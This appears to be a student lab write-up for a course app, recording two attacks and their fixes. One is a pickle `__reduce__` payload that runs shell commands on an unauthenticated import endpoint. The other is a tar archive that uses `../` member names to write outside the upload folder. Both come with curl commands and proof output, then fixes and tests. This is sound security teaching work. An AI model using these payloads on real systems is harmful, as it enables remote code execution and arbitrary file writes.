# Lab 7 - Dangerous conveniences: evidence (Task 7)

## Attack 1 - Pickle runs code

The payload's `__reduce__` runs this during `pickle.loads`:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("__import__('os').system('echo HACKED > /tmp/grouppay-lab7-proof') or {'expenses': []}",))
```

```bash
curl -X POST "$BASE/reports/import" -H 'Content-Type: application/octet-stream' --data-binary @evil.pkl
{"imported_rows":0}

cat /tmp/grouppay-lab7-proof
HACKED
```

**Result:** 200, and the server ran our code. No login was needed.

**Fix:** the import only accepts JSON up to 1 MB and checks it against `ReportIn`. The same request now gets 422 and writes no file.

**Test:** `test_pickle_rejected` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)

## Attack 2 - Tar writes outside `uploads/`

Run on the starter code (commit `7289221`) with Python 3.9.6, FastAPI 0.128.8 and uvicorn 0.39.0. Task 5 already blocks `.tar` files on newer code.

```bash
tar -tPf evil.tar
innocent.txt
../../../../../../../../tmp/grouppay-tar-proof

curl -X POST "$BASE/groups/1/receipt" -F "file=@evil.tar;filename=receipt.tar"
{"stored":"uploads/receipt.tar"}

cat /tmp/grouppay-tar-proof
HACKED
```

**Result:** 200, and `extractall` followed the `../` in the member name.

**Policy:** archives are rejected.

**Fix:** only PNG and JPEG files are accepted (due to Task 5), and the unpacking code is removed.

**Test:** `test_tar_rejected` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)
